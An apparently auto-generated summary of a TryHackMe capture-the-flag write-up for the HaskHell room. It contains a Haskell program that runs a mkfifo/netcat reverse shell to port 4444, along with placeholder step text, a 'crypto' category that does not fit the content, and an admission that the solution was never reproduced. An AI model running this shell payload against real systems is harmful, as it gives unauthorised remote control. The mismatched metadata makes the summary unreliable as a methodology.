# HaskHell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-087CA957DFD677C8`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/haskhell.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/haskhell.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Public tryhackme write-up for HaskHell.

## Concept

Reproduce the documented solution for HaskHell and recover the flag.

## Objective

Reproduce the documented solution for HaskHell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

dirb, netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
import System.Cmd
 
main = system "ls"

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
import System.Cmd
 
main = system "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 4444 >/tmp/f"

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/haskhell.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/haskhell.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
